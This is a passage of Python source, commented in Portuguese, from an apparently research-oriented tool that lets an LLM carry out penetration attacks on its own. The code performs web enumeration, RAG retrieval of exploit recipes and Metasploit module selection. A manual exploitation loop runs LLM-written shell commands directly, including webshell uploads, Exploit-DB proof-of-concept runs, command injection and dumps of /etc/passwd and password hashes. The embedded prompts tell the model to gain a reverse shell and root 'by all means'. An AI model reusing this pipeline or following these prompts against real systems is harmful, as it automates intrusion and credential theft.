                           r"score-board|encryptionkeys)[A-Za-z0-9_\-/]*)[\"'`]")
                    for m in re.finditer(pat, js):
                        rt = m.group(1)
                        if not rt.startswith("/"): rt = "/" + rt
                        routes.add(rt.split("?")[0][:60])
            for rt in sorted(routes)[:25]: _add("route: " + rt)
            _root = (body[:2000] if body else b"")
            for p in ("/rest", "/api", "/graphql", "/.git/HEAD", "/actuator",
                      "/swagger.json", "/openapi.json", "/ftp"):
                c4, _h4, b4 = _get(p, 4000)
                if not c4 or c4 in (404, 501):
                    continue
                if c4 == 200 and _root and b4[:2000] == _root:
                    continue   # catch-all da SPA (mesma index.html): nao e endpoint real
                _add("probe %s -> HTTP %s" % (p, c4))

        try:
            import subprocess
            scripts_n = "http-enum,http-title,http-headers,http-methods,http-robots.txt"
            cmd = ["nmap", "-Pn", "-T4", "-p", str(port), "--script", scripts_n,
                   "--host-timeout", "100s", "-oN", "-", self.target_ip]
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=140).stdout
            for ln in out.splitlines():
                t = ln.strip()
                if t.startswith("|") or "http-" in t:   # NAO as linhas N/tcp open (ruido)
                    _add(t.lstrip("|_ ").strip())
        except Exception:
            pass

        text = "\n".join(findings).strip()
        if not text:
            return "(nenhum caminho/app relevante descoberto na enumeracao web)"
        if len(text) > 1800:
            text = text[:1800] + "\n...(truncado)"
        return text

    def custom_cards_for_port(self, port):
        """Devolve o texto dos custom cards do usuario JA PROVISIONADOS cuja porta
        casa com esta, para garantir que essa intel autoritativa chegue a decisao
        (a busca semantica pura perdia 1 vetor entre ~940). So atua com RAG ligado;
        sem card provisionado p/ a porta, devolve "" (no-op). Nao injeta resposta:
        e conteudo que o proprio usuario colocou no KB."""
        if not self.use_rag:
            return ""
        try:
            from src import custom_cards as _cc
        except Exception:
            return ""
        try:
            cards = _cc.list_cards()
        except Exception:
            return ""
        blocks = []
        for c in cards:
            if not c.get("provisioned"):
                continue
            try:
                if str(c.get("port")) != str(port):
                    continue
            except Exception:
                continue
            try:
                blocks.append(_cc.build_text(c))
            except Exception:
                pass
        if not blocks:
            return ""
        return ("--- CUSTOM SCENARIO INTEL FOR THIS PORT (user-provisioned, "
                "AUTHORITATIVE - prefer this exact module/options) ---\n\n"
                + "\n\n".join(blocks))

    def web_app_cards(self, web_context):
        """Para cada app/path descoberto na enum web, faz uma query FOCADA no RAG
        e junta os cards-receita especificos, garantindo que cheguem ao prompt
        (a query misturada por banner afunda as receitas de app)."""
        if not self.use_rag or not self.rag:
            return ""
        apps = []
        for ln in web_context.splitlines():
            t = ln.strip().lstrip("|_ ").strip()
            m = re.match(r"^(/\S*):\s*(.+)$", t)
            if m:
                label = m.group(2).strip()
                low = label.lower()
                generic = any(w in low for w in ("potentially interesting",
                              "directory", "folder", "listing", "test page",
                              "information file", "icons", "index"))
                if generic:
                    continue   # path-ruido: nao vira termo de busca
                if label and label not in apps:
                    apps.append(label)
            elif "dav" in t.lower() and "server" in t.lower():
                if "webdav upload" not in apps:
                    apps.append("webdav upload")
            elif "x-powered-by" in t.lower() and "php" in t.lower():
                if "php cgi argument injection" not in apps:
                    apps.append("php cgi argument injection")
        if not apps:
            return ""
        seen, blocks = set(), []
        for app in apps[:6]:
            try:
                docs = self.rag.query(
                    f"attack recipe for {app} web application metasploit module "
                    f"targeturi payload", k=4)
            except Exception:
                continue
            tactic = [d for d in docs if "manual/tactic/" in d.page_content]
            other = [d for d in docs if "manual/tactic/" not in d.page_content]
            for d in (tactic[:1] + other[:1]):
                name = next((l.strip() for l in d.page_content.splitlines()
                             if l.strip().startswith("NAME:")), "")
                if name and name not in seen:
                    seen.add(name)
                    blocks.append(d.page_content)
        if not blocks:
            return ""
        return ("--- RECIPES FOR DISCOVERED WEB APPS (PRIORITIZE THESE over "
                "generic enumeration) ---\n\n" + "\n\n".join(blocks))

    def run_manual_exploit(self, port, banner, web_context="", rag_context="",
                           max_rounds=4):
        """TIER C: exploracao MANUAL autonoma (fora do Metasploit). O LLM AUTORA
        comandos de shell (curl/python3/perl/wget) executados NO ATACANTE (este
        host); a saida real volta ao LLM ate confirmar execucao de codigo no
        alvo. Request/response (sem reverse shell): ideal p/ webshell e PoC HTTP.
        Retorna True se confirmou execucao (success_check presente na saida)."""
        import subprocess
        tools = ("curl, wget, python3, perl, bash, openssl, nc, "
                 "mysql/mariadb-client (use --skip-ssl on old MySQL 5.x), psql, "
                 "smbclient (old SMB1: --option 'client min protocol=NT1'), snmpwalk, "
                 "redis-cli. For legacy SSL/TLS use: "
                 "openssl s_client -connect H:P -cipher 'ALL:@SECLEVEL=0' -tls1. "
                 "searchsploit (Exploit-DB: 'searchsploit <product> <version>' finds PoCs; "
                 "'searchsploit -m <EDB-ID>' copies one to the cwd, then run it with "
                 "python3/perl/ruby/bash).")
        from src import searchsploit as _ss
        _info = self.services.get(port, {}) if hasattr(self, "services") else {}
        _terms = (f"{_info.get('product','')} {_info.get('version','')}".strip() or banner or "").strip()
        sploit_context = _ss.search_text(_terms) if _ss.available() else ""
        if sploit_context:
            print(f"{C_CYAN}--- [SEARCHSPLOIT] PoCs do Exploit-DB para '{_terms}' ---{C_RESET}")
            print(f"{C_CYAN}{sploit_context}{C_RESET}")
        # CVEs especificos desta versao (feed NVD/CIRCL ja ingerido no RAG) ->
        # o LLM mira um CVE concreto via PoC, em vez de improvisar. Sem chamada
        # de LLM extra: so recuperacao do RAG (escala pelo feed, nao por cards).
        cve_context = ""
        if self.use_rag and self.rag:
            try:
                _cd = self.rag.query(
                    f"CVE vulnerabilities and public exploits for {_terms} port {port}", k=5)
                cve_context = "\n\n".join(x.page_content for x in _cd[:5])
            except Exception:
                pass
        workdir = f"/tmp/ragsploit_work/{self.target_ip}_{port}"
        try:
            os.makedirs(workdir, exist_ok=True)
        except Exception:
            workdir = "/tmp"
        history = []
        # Canary inforjavel: um token aleatorio que SO pode aparecer na resposta se
        # o atacante conseguir fazer o ALVO emiti-lo (echo via RCE, arquivo escrito
        # e lido de volta pelo app...). Pagina estatica benigna nunca o contem, o
        # que elimina os falsos positivos de "PWNED por boilerplate".
        import secrets as _secrets
        canary = "RAGSPLOIT_%s" % _secrets.token_hex(6)
        transcript = []   # registro por rodada (cmd + saida + veredito da prova),
                          # salvo SEMPRE (inclusive na falha) p/ diagnosticar o TIER C.
        print(f"\n{C_MAGENTA}>>> [FASE 3] EXPLORACAO (MANUAL / TIER C){C_RESET}")
        for rnd in range(1, max_rounds + 1):
            hist_txt = "\n".join(f"$ {c}\n{o[:600]}" for c, o in history[-4:]) \
                or "(no commands run yet)"
            prompt = f"""
YOU ARE A PENTESTER doing MANUAL exploitation in a CONTROLLED LAB because no
Metasploit module fits (recent CVE, or an eval-only module blocked by badchars).
Target {self.target_ip}:{port}. You run commands on the ATTACKER host
({self.attacker_ip}). SERVICE BANNER: "{banner}"

WEB ENUMERATION (discovered paths/apps):
{web_context}

KNOWLEDGE BASE (RAG):
{rag_context}

TOOLS on the attacker shell: {tools}. Prefer REQUEST/RESPONSE code execution
(e.g. upload a webshell via WebDAV PUT, then GET it with a command) over reverse
shells (nc + native clients available; pick the one matching the SERVICE BANNER: web->curl; mysql->'mysql --skip-ssl'; smb->smbclient; old SSL->openssl s_client @SECLEVEL=0). Target each command at {self.target_ip}.

EXPLOIT-DB CANDIDATES (standalone PoCs; `searchsploit -m <EDB-ID>` copies one into the cwd, then run it with python3/perl/ruby/bash pointed at {self.target_ip}:{port}):
{sploit_context}

KNOWN CVEs FOR THIS EXACT VERSION (from the CVE feed in the RAG; prefer targeting a
specific CVE that matches the banner, via a searchsploit PoC or a native client):
{cve_context}

HOW TO USE A PoC (this is how we cover CVEs that have NO Metasploit module - scales
via the Exploit-DB corpus, not via hand-written recipes):
1) searchsploit -m <EDB-ID>  copies the PoC file into the current working dir.
2) head -40 <file>  to READ its usage/required args BEFORE running (never run blind).
3) run it with the matching interpreter (python3/ruby/perl/bash; for .c use
   'gcc file.c -o x && ./x'), pointed at {self.target_ip}:{port}, and set
   LHOST={self.attacker_ip} if the PoC needs a callback.
4) if it errors (missing arg, python2 idiom, lib), READ the traceback and fix the
   command; do not install anything. Try the next candidate/CVE if a PoC is dead.
5) SUCCESS = PROOF in the output (a shell, uid=, dumped rows/file contents, a
   written artifact). A printed version/banner is NOT proof.

COMMANDS ALREADY RUN AND THEIR OUTPUT:
{hist_txt}

PROOF — HOW THIS RUN IS SCORED (read carefully, this is enforced deterministically):
A run only counts as PWNED if the TARGET itself produces proof of exploitation.
Benign-page boilerplate is REJECTED automatically and does NOT count, so never use
as success_check: 'user_token', 'Welcome', 'Location:', 'login', a page <title>,
an HTML tag, an HTTP status/header, a session-cookie name, or the bare words
'token'/'admin'/'success'. Those appear on normal pages WITHOUT any exploit.
STRONGEST PROOF = THE CANARY: make the TARGET emit this exact string back to you:
  CANARY = {canary}
e.g. command injection `;echo {canary}`, or write it to a file via the app then
read the file back through the app, or have a PoC print it. If the canary appears
in the response, exploitation on the target is proven beyond doubt. PREFER THIS.
Otherwise valid proof is dumped protected data that a benign page never returns:
`uid=` from `id`, a /etc/passwd line, password hashes, a decoded auth-token VALUE
(not the word "token"), another user's private record.

Return JSON ONLY:
{{
  "commands": ["shell command 1", "shell command 2"],
  "success_check": "the EXACT proof substring to look for in the response (prefer the canary {canary}; else dumped data like uid= or a /etc/passwd line). NEVER page boilerplate.",
  "done": false,
  "reason": "what you are trying and why"
}}
PAYLOAD / SHELL-QUOTING RULES (the #1 cause of failed web PoCs - follow exactly):
- A single quote ' is LITERAL in a JSON body: send a plain ' and do NOT
  backslash-escape it nor use any hex/unicode escape for it. In a URL use %27.
- A body containing ' must NOT be wrapped in shell SINGLE quotes (the ' closes
  the quote). For HTTP that sends JSON, STRONGLY PREFER python3 over curl: build
  a dict and json.dumps it (Python does all the escaping), and wrap the whole
  python3 -c "..." in shell DOUBLE quotes. This sidesteps every quoting trap.
- success_check must be PROOF in the HTTP response: the canary {canary} (best),
  or dumped protected data. A field NAME like "token"/"authentication" is NOT
  proof (it exists on benign pages) - use the decoded VALUE or the canary instead.

If the output above already proves execution on the target, set done=true.
"""
            resp = self.ask_llm_robust(prompt, expect_json=True)
            plan, perrs = llm_schema.validate_action_plan(resp, default_check="")
            if plan is None:
                # Rodada ruim (sem JSON valido apos retries): NAO mata o TIER C;
                # registra e segue p/ a proxima rodada com um lembrete corretivo.
                print(f"{C_RED}[MANUAL] Sem JSON valido do LLM (rodada {rnd}/{max_rounds}); seguindo.{C_RESET}")
                history.append(("(no valid command this round)", "Your previous "
                    "reply was not valid JSON. Reply with ONLY the JSON object."))
                continue
            if perrs:
                print(f"{C_YELLOW}[MANUAL] schema: {'; '.join(perrs)}{C_RESET}")
            check = plan["success_check"]
            print(f"{C_BLUE}[MANUAL] {plan['reason'] or '(sem motivo)'}{C_RESET}")
            cmds = plan["commands"]
            if plan["done"] and not cmds:
                break
            for cmd in cmds:
                print(f"{C_YELLOW}[MANUAL] $ {cmd}{C_RESET}")
                try:
                    r = subprocess.run(["bash", "-c", cmd], capture_output=True,
                                       text=True, timeout=self._t("manual_cmd"), cwd=workdir)
                    output = (r.stdout or "") + (r.stderr or "")
                except Exception as e:
                    output = f"[erro ao executar: {e}]"
                output = output[:4000]
                print(f"{C_CYAN}{output}{C_RESET}")
                history.append((cmd, output))

                # PORTAO DE PROVA deterministico: nao basta `check in output` — o
                # criterio frouxo (escolhido pelo LLM) era a fonte dos falsos
                # positivos. So conta como PWNED se a prova for CANARY/TOKEN/STRONG,
                # ou um success_check presente, especifico e NAO-boilerplate (MEDIUM).
                # A prova e avaliada sobre a saida SEM o eco do comando: um canary/
                # substring embutido no proprio comando casa consigo mesmo quando o
                # comando falha e e reimpresso (ex.: SyntaxError de python3 -c). A
                # saida CRUA segue salva na evidencia para forense.
                clean_out = _strip_command_echo(output, cmd)
                verified, strength, reason = classify_manual_proof(check, clean_out, canary)
                jwt_proof = self._extract_proof(clean_out)
                if not verified and jwt_proof:
                    verified, strength, reason = True, "TOKEN", jwt_proof
                transcript.append({"round": rnd, "command": cmd, "success_check": check,
                                   "output": output[:800], "verified": verified,
                                   "strength": strength, "reason": reason})

                if verified:
                    proof = jwt_proof or self._extract_proof(clean_out)
                    print(f"{C_GREEN}[***] SUCESSO MANUAL [{strength}] — {reason}{C_RESET}")
                    self.manual_access = {"port": port, "command": cmd,
                                          "output": output, "success_check": check,
                                          "proof": proof, "proof_strength": strength,
                                          "proof_reason": reason, "canary": canary}
                    self.evidence["manual_shell"] = output
                    self.evidence["manual_proof"] = {"port": port, "request": cmd,
                                                     "success_check": check,
                                                     "response": output, "proof": proof,
                                                     "proof_strength": strength,
                                                     "proof_reason": reason}
                    self.history.append(f"[SUCESSO MANUAL/{strength}] Porta {port}: {cmd}")
                    if proof:
                        print(f"{C_GREEN}[PROVA] {proof}{C_RESET}")
                    try:
                        self.save_evidence_file(port, cmd, check, output, proof,
                                                strength=strength, reason=reason)
                    except Exception as _e:
                        print(f"{C_RED}[EVIDENCIA] nao salvou arquivo: {_e}{C_RESET}")
                    self._save_manual_transcript(port, transcript, canary,
                                                 outcome="PWNED (%s)" % strength)
                    return True

                # Houve um match frouxo? Rejeita, explica e realimenta o LLM para
                # que a proxima rodada busque prova REAL (idealmente o canary).
                if check and check in output:
                    print(f"{C_YELLOW}[MANUAL] REJEITADO [{strength}]: {reason}. "
                          f"Nao conta como invasao.{C_RESET}")
                    history.append(("(proof rejected)",
                        "Your success_check '%s' was REJECTED as benign boilerplate "
                        "(%s). It is NOT proof of exploitation. Get the TARGET to emit "
                        "the canary %s, or dump protected data (uid=, /etc/passwd, "
                        "hashes), and set success_check to THAT." % (check, strength, canary)))
        print(f"{C_RED}[MANUAL] Esgotadas as rodadas sem confirmar execucao.{C_RESET}")
        self._save_manual_transcript(port, transcript, canary,
                                     outcome="FALHA (sem prova de execucao)")
        return False

    def _save_manual_transcript(self, port, transcript, canary, outcome=""):
        """Grava o transcript do TIER C (comando + saida + veredito da prova por
        rodada), SEMPRE — inclusive na falha. Sem isto, quando o TIER C nao obtem
        acesso nao sobra registro do que foi tentado (o evidence_ so e escrito no
        sucesso), impossibilitando diagnosticar POR QUE falhou."""
        try:
            now = datetime.datetime.now()
            safe_ip = self.target_ip.replace(".", "_")
            fn = "manual_tier_c_%s_%s_%s.txt" % (safe_ip, port, now.strftime("%Y-%m-%d_%H-%M-%S"))
            fp = os.path.join(LOOT_DIR, fn)
            L = ["=" * 60, "TRANSCRIPT TIER C (exploracao manual guiada por RAG)", "=" * 60,
                 "DATA: %s" % now, "ALVO: %s:%s" % (self.target_ip, port),
                 "CANARY desta sessao: %s" % canary, "RESULTADO: %s" % outcome,
                 "RODADAS executadas: %d" % len(transcript), "=" * 60]
            if not transcript:
                L.append("(nenhum comando chegou a ser executado)")
            for t in transcript:
                L += ["-" * 60,
                      "[rodada %s] veredito=%s (%s)" % (t["round"],
                           "ACEITO:" + t["strength"] if t["verified"] else "REJEITADO:" + t["strength"],
                           t["reason"]),
                      "success_check declarado: %r" % t["success_check"],
                      "COMANDO:", t["command"],
                      "SAIDA (ate 800 chars):", t["output"]]
            L.append("=" * 60)
            with open(fp, "w", encoding="utf-8") as f:
                f.write("\n".join(L))
            print(f"{C_CYAN}[TIER C] transcript salvo: {fp}{C_RESET}")
        except Exception as e:
            print(f"{C_RED}[TIER C] nao salvou transcript: {e}{C_RESET}")

    def map_cves(self, port, banner, rag_context="", web_context=""):
        """MODO 2a (coverage_map): mapeia, SEM explorar, as CVEs/vulnerabilidades
        candidatas para o servico desta porta (IA + RAG + base de CVEs). Grava em
        self.coverage[port] p/ a secao COBERTURA POR SERVICO do relatorio."""
        print(f"\n{C_MAGENTA}>>> [COBERTURA] Mapeando CVEs da porta {port} ({banner}){C_RESET}")
        cve_ctx = ""
        if self.use_rag and self.rag:
            try:
                svc = self.services.get(port, {}) if hasattr(self, "services") else {}
                terms = ("%s %s" % (svc.get("product", ""), svc.get("version", ""))).strip() or banner
                docs = self.rag.query(f"CVE vulnerabilities and exploits for {terms} port {port}", k=6)
                cve_ctx = "\n\n".join(d.page_content for d in docs[:6])
            except Exception:
                pass
        prompt = f"""
YOU ARE A VULNERABILITY ASSESSMENT ANALYST (CONTROLLED LAB). Do NOT exploit —
only MAP candidate vulnerabilities for ONE service.
TARGET {self.target_ip}:{port}
SERVICE BANNER: "{banner}"
OS (recon): {getattr(self, 'os_hint', 'unknown')}

KNOWLEDGE BASE (RAG + recent CVEs):
{rag_context}
{cve_ctx}

WEB ENUMERATION (if any):
{web_context}

List the MOST LIKELY CVEs / known vulnerabilities affecting THIS service, based
strictly on the banner/version and the knowledge base. For each, give the
Metasploit module that applies (if any) and a one-line reason. Be precise; do NOT
invent CVEs you are not reasonably confident about.

Return JSON ONLY:
{{"service":"<product/version you inferred>",
  "candidates":[{{"cve":"CVE-YYYY-NNNN","severity":"high|medium|low|unknown",
                  "module":"metasploit/module/or/empty","why":"short reason"}}],
  "note":"overall assessment"}}
"""
        resp = self.ask_llm_robust(prompt, expect_json=True)
        obj = llm_schema.loads(resp) or {}
        if not isinstance(obj, dict):
            obj = {}
        clean = []
        for c in (obj.get("candidates") or []):
            if not isinstance(c, dict):
                continue
            clean.append({"cve": str(c.get("cve", "")).strip(),
                          "severity": str(c.get("severity", "unknown")).strip().lower(),
                          "module": str(c.get("module", "") or "").strip(),
                          "why": str(c.get("why", "")).strip()[:200]})
        rec = {"service": (obj.get("service") or banner),
               "candidates": clean[:12], "note": str(obj.get("note", "")).strip()}
        self.coverage[str(port)] = rec
        self.record_engine(port, "ASSESSMENT (mapa de CVEs)", strategy="coverage_map",
                           detail="%d CVE(s) candidata(s)" % len(clean),
                           outcome="mapeado (sem exploracao)")
        _cve_line = ", ".join(c["cve"] for c in clean if c["cve"]) or "(nenhuma CVE candidata)"
        print(f"{C_CYAN}[COBERTURA] Porta {port}: {_cve_line}{C_RESET}")
        if rec["note"]:
            print(f"{C_CYAN}[COBERTURA] {rec['note']}{C_RESET}")
        try:
            self.add_explain_step(port, banner, "coverage_map", "ASSESSMENT (mapa de CVEs)",
                                  "N/A", rec["note"] or _cve_line, rag_context)
            self.update_explain_outcome(port, "mapeado: " + _cve_line)
        except Exception:
            pass
        return rec

    def render_coverage(self):
        """Linhas da secao COBERTURA POR SERVICO (modo cobertura)."""
        cov = getattr(self, "coverage", None) or {}
        if not cov:
            return []
        out = ["", "[COBERTURA POR SERVICO - CVEs CANDIDATAS (modo assessment)]"]
        for p in sorted(cov, key=lambda x: int(x) if str(x).isdigit() else 0):
            rec = cov[p]
            out.append("  - porta %s (%s):" % (p, rec.get("service", "?")))
            cands = rec.get("candidates") or []
            if not cands:
                out.append("      (nenhuma CVE candidata)")
            for c in cands:
                mod = (" | %s" % c["module"]) if c.get("module") else ""
                out.append("      * %s [%s]%s - %s" % (
                    c.get("cve", "?"), c.get("severity", "?"), mod, c.get("why", "")))
            if rec.get("note"):
                out.append("      nota: %s" % rec["note"])
        return out

    def attack_target(self):
        """Ataca um alvo JA reconhecido (self.services/open_ports/os_hint prontos):
        loop FASE 2->3, pos-exploracao, privesc, relatorio e narrativa. Corpo do
        antigo run() a partir da FASE 2 (comportamento preservado)."""
        modo_fase2 = "100% RAG DRIVEN" if self.use_rag else "LLM ONLY - SEM RAG (baseline)"
        print(f"\n>>> [FASE 2] ANALISE DINAMICA ({modo_fase2})")
        wordlist_creds = self.load_credentials()

        # Fila de ataque: em falha, a porta volta p/ a fila para o LLM escolher
        # uma ESTRATEGIA alternativa (fallback guiado pelo modelo, nao hardcoded).
        # No resume (item 5), portas ja resolvidas (terminal) sao puladas.
        attack_queue = []
        for pp, bb in self.open_ports.items():
            if self.state.is_resumed and self.state.is_terminal(pp):
                print(f"{C_YELLOW}[RESUME] Porta {pp} ja resolvida "
                      f"({self.state.port(pp)['status']}); pulando.{C_RESET}")
                continue
            attack_queue.append((pp, bb, "", []))
        if self.shuffle_ports and len(attack_queue) > 1:
            import random
            random.shuffle(attack_queue)
            print(f"{C_YELLOW}[*] Ordem dos servicos embaralhada (anti-vies): "
                  f"{[q[0] for q in attack_queue]}{C_RESET}")
        MAX_STRATS = 3  # tentativas de estrategia por porta
        while attack_queue:
            port, banner, fail_note, tried = attack_queue.pop(0)
            _prev_note = ""
            creds_block = ""
            brute_directive = "" if self.allow_brute else ">>> BRUTE FORCE IS DISABLED for this run: 'brute_force' is NOT an available strategy. NEVER output strategy 'brute_force'. For auth services go straight to an exploit if one matches; otherwise enumeration or skip. <<<"
            if self.found_creds:
                _cl = [f"{c['user']}:{c['pass']} (port {c['port']} {c['service']})" for c in self.found_creds[:8]]
                creds_block = "AVAILABLE CREDENTIALS (already obtained; REUSE across services and for authenticated modules): " + "; ".join(_cl)
            if tried:
                _prev_note = (
                    "\n            PREVIOUS ATTEMPTS ON THIS PORT (already tried: "
                    + ", ".join(tried) + f"; last result: {fail_note}). "
                    "Choose a DIFFERENT strategy for THIS port now (if brute_force "
                    "failed, try exploit_cve; if exploit failed, try brute_force or "
                    "manual), or 'skip' if nothing else is viable.\n")
            print(f"\n{C_CYAN}--- ALVO: PORTA {port} ({banner}) ---{C_RESET}")

            # RECON WEB primeiro: os achados enriquecem a QUERY do RAG e o prompt.
            web_context = "(nao e um servico web)"
            web_sig = ""
            if self._is_web(port, banner):
                print(f"\n{C_CYAN}--- [RECON WEB] enumerando porta {port} (nmap http NSE)... ---{C_RESET}")
                web_context = self.web_enumerate(port)
                print(f"{C_CYAN}{web_context}{C_RESET}\n")
                _sig = []
                for _l in web_context.splitlines():
                    _t = _l.strip(); _low = _t.lower()
                    if not _t:
                        continue
                    if (re.match(r"^\d+/tcp", _t) or _low.startswith("nmap ")
                            or _low.startswith("starting nmap") or "scan report" in _low
                            or "host is up" in _low or _low.startswith("not shown")):
                        continue   # eco do nmap / estado de porta: ruido que polui a query
                    if (_t.startswith("route:") or _t.startswith("/")
                            or _low.startswith(("title:", "server:", "x-powered-by:",
                                                "meta ", "probe ", "get "))
                            or "dav" in _low or "powered" in _low
                            or "www-authenticate" in _low or "set-cookie" in _low):
                        _sig.append(_t)
                web_sig = " ".join(_sig)[:500]
            
            if not self.use_rag:
                rag_context = ("AVISO RAG DESATIVADO: decida com base APENAS no "
                               "reconhecimento (banner/porta/versao) e no seu conhecimento previo.")
            else:
                rag_context = "Nenhuma informacao especifica encontrada no RAG."
                try:
                    docs = []
                    if self._is_web(port, banner):
                        q_web = (f"web application exploitation recipe for {banner} "
                                 f"on port {port}: SQL and NoSQL injection, broken "
                                 f"authentication and JWT, access control IDOR, XSS "
                                 f"and business logic flaws; manual tactics, endpoints "
                                 f"and payloads. {web_sig}")
                        q_msf = (f"attack recipe for web service {banner} port {port}: "
                                 f"which metasploit module, exact options, TARGETURI and "
                                 f"payload. {web_sig}")
                        _seen = set()
                        # Pool mais largo (k=10 por query) p/ que cards autoritativos
                        # (red_team_intel / custom cards, 1 vetor cada entre ~940) entrem
                        # no conjunto; o re-rank abaixo os flutua acima dos distratores.
                        for _q in (q_web, q_msf):
                            try:
                                for _d in self.rag.query(_q, k=10):
                                    _k = _d.page_content[:120]
                                    if _k not in _seen:
                                        _seen.add(_k); docs.append(_d)
                            except Exception:
                                pass
                        # Re-rank por TYPE/RANK/plataforma (mesmo criterio do benchmark):
                        # antes o pipeline real usava so similaridade pura e o peso
                        # red_team_intel=6.0 nunca era aplicado aqui (bug de recuperacao).
                        docs = self.rag.rerank_docs(docs, banner=banner, k=8)
                    else:
                        query = (f"attack recipe for port {port} service banner {banner}: "
                                 f"which metasploit module, exact options and payload to use. {web_sig}")
                        docs = self.rag.query_reranked(query, k=8, pool=20, banner=banner)
                    if docs: rag_context = "\n\n".join([d.page_content for d in docs[:8]])
                    if self._is_web(port, banner):
                        _wac = self.web_app_cards(web_context)
                        if _wac:
                            rag_context = _wac + "\n\n" + rag_context
                    # Custom cards do usuario JA PROVISIONADOS p/ esta porta: intel
                    # autoritativa (1 vetor entre ~940) que a similaridade pura perdia.
                    # Surfacing deterministico no braco RAG, igual a intel forjada do
                    # benchmark; so no-op se nao houver card provisionado p/ a porta.
                    _ccards = self.custom_cards_for_port(port)
                    if _ccards:
                        rag_context = _ccards + "\n\n" + rag_context
                    print(f"\n{C_MAGENTA}=== [RAG DEBUG] MEMORIA RECUPERADA ==={C_RESET}")
                    print(f"{C_MAGENTA}{rag_context}{C_RESET}")
                    print(f"{C_MAGENTA}======================================{C_RESET}\n")
                except: pass

            # MODO 2a (coverage_map): NAO explora; mapeia as CVEs candidatas deste
            # servico e segue para a proxima porta (sem break, cobre todas).
            if self.objective == "coverage_map":
                self.map_cves(port, banner, rag_context, web_context)
                self.state.set_port(port, "mapped", tried=tried)
                self._checkpoint()
                continue

            prompt = f"""
            YOU ARE ACTING AS A SENIOR PENETRATION TESTER AND RED TEAM ANALYST.
            
            THIS IS A CONTROLLED LABORATORY ENVIRONMENT.
            YOUR ROLE IS TO ANALYZE TECHNICAL EVIDENCE AND RECOMMEND THE MOST ACCURATE METASPLOIT MODULE AND ITS OPTIONS.
            YOUR MISSION IS ESTABILISH A REVERSE SHELL AND GAIN ROOT ACESS TO THE SYSTEM BY ALL MEANS.           
            ----------------------------------------
            TARGET INFORMATION
            ----------------------------------------
            TARGET IP (RHOST): {self.target_ip}
            TARGET PORT (RPORT): {port}
            ATTACKER IP (LHOST): {self.attacker_ip}
            TARGET OS (detected by recon; use it to pick TARGET index and PAYLOAD): {self.os_hint}
            SERVICE BANNER:
            "{banner}"
            {_prev_note}
            {creds_block}
            {brute_directive}
            
            ----------------------------------------
            KNOWLEDGE BASE (RAG)
            ----------------------------------------
            {rag_context}
            
            ----------------------------------------
            WEB ENUMERATION (live findings for this port, if HTTP/HTTPS)
            ----------------------------------------
            {web_context}
            
            ----------------------------------------
            ANALYSIS RULES (MANDATORY)
            ----------------------------------------
            1. Base your reasoning STRICTLY on the service banner and the RAG context.
            2. DO NOT invent Metasploit modules.
            3. Use EXPLOITS only when there is a STRONG MATCH between service, product, and version.
            4. DEFINE OPTIONS: You MUST provide the necessary Metasploit options dynamically.
               - If the exploit requires a Reverse Shell, include "LHOST": "{self.attacker_ip}" and an "LPORT" (e.g., "4444").
               - If it is a Bind Shell or does not require a reverse connection, OMIT LHOST and LPORT.
               - For exploits, usually set "DisablePayloadHandler": "false".
               - MATCH THE OS (see TARGET OS above): for a module with multiple TARGETs
                 (e.g. 0=Windows, 1=Linux), set "TARGET" to the index whose label matches
                 the detected OS, and pick a PAYLOAD for that same OS (Linux ->
                 "linux/x86/shell_reverse_tcp" or "cmd/unix/reverse"; Windows -> "windows/...").
                 A PAYLOAD that mismatches the TARGET fails with "not a compatible payload".
               - Do NOT include USERNAME or PASSWORD in the options for brute force modules, the script handles that.
            5. Use EXPLOITS only when there is a STRONG MATCH between:
               - service
               - product
               - version
               - known vulnerability (CVE or backdoor)
            6. If the service involves authentication (FTP, SSH, SMB, DB):
               - Prefer login or authentication scanners before exploits and try brute force if viable.
            7. If uncertainty exists:
               - Choose a SAFE ENUMERATION strategy.
            8. For HTTP/HTTPS services: a server banner (Apache/nginx/PHP) does NOT
               identify the vulnerable app. Read the WEB ENUMERATION findings above.
               IF a known-vulnerable app/path was DISCOVERED (e.g. /phpMyAdmin/,
               /tikiwiki/, /twiki/, Drupal, WordPress, Jenkins, Struts, WebDAV, or
               "X-Powered-By: PHP/5.x") and the KNOWLEDGE BASE has a recipe for it,
               you MUST choose strategy "exploit_cve" with THAT module and set the
               exact path in "TARGETURI" (e.g. "TARGETURI": "/tikiwiki/"). Do NOT
               fall back to a version scanner (http_version) when an exploitable app
               was found. Choose enumeration (dir_scanner) ONLY if the WEB
               ENUMERATION discovered nothing exploitable.
               
            ----------------------------------------
            TASK
            ----------------------------------------
            1. Identify the most likely SERVICE and PRODUCT based on the banner.
            2. Decide the SAFEST and MOST EFFECTIVE NEXT STEP.
            3. Recommend ONE Metasploit module that best fits the evidence.
            4. Justify your decision using ONLY technical reasoning.
            5. Select Strategy:
               - "brute_force": for authentication services, using an authentication login scanner (never for a backdoor/exploit).
               - "enumeration": ONLY for version scanners or simple checks (NO credentials used).
               - "exploit_cve": when product and version strongly match a known vulnerability or backdoor (reason from the banner and the RAG knowledge; do not rely on hardcoded examples).
               - "manual": when NO Metasploit module fits (recent CVE with no module, or an eval-only module blocked by badchars). Exploit by hand via shell tools (webshell upload via WebDAV PUT, curl/python PoC). For "manual" you may leave module_name empty.
               - "skip": If unknown
            STRATEGY PRECEDENCE (pick the FIRST that applies):
               a) STRONG version match to a known exploit, especially an
                  UNAUTHENTICATED RCE/backdoor -> exploit_cve FIRST (do not
                  waste the turn on brute force when a real exploit exists).
               b) Auth service whose exploit NEEDS creds -> brute_force to get
                  creds, then chain the exploit on the next step.
               c) Auth service with no public exploit -> brute_force alone.
               d) Uncertain -> enumeration.
               
               
            ----------------------------------------
            OUTPUT FORMAT (JSON ONLY)
            ----------------------------------------
            {{
              "module_type": "auxiliary" | "exploit",
              "module_name": "category/service/module_name",
              "strategy": "enumeration" | "brute_force" | "exploit_cve" | "manual",
              "options": {{"OPT_NAME": "OPT_VALUE"}},
              "confidence": "HIGH" | "MEDIUM" | "LOW",
              "reason": "Explain your decision"
            }}
            
            IMPORTANT:
            - If no strong exploit candidate exists, return a scanner with LOW or MEDIUM confidence.
            - Precision is more important than aggression.
            - Your goal is accuracy, not exploitation speed.
            """
            
            # --- DECISAO: validada por schema + vocabulario FECHADO (itens 1 e 2) ---
            resp = self.ask_llm_robust(prompt, expect_json=True)
            decision, derrs = llm_schema.validate_decision(resp)
            if decision is None:
                # Sem JSON valido apos retries = modelo indisponivel; sem fallback
                # hardcoded (invariante de pesquisa preservado).
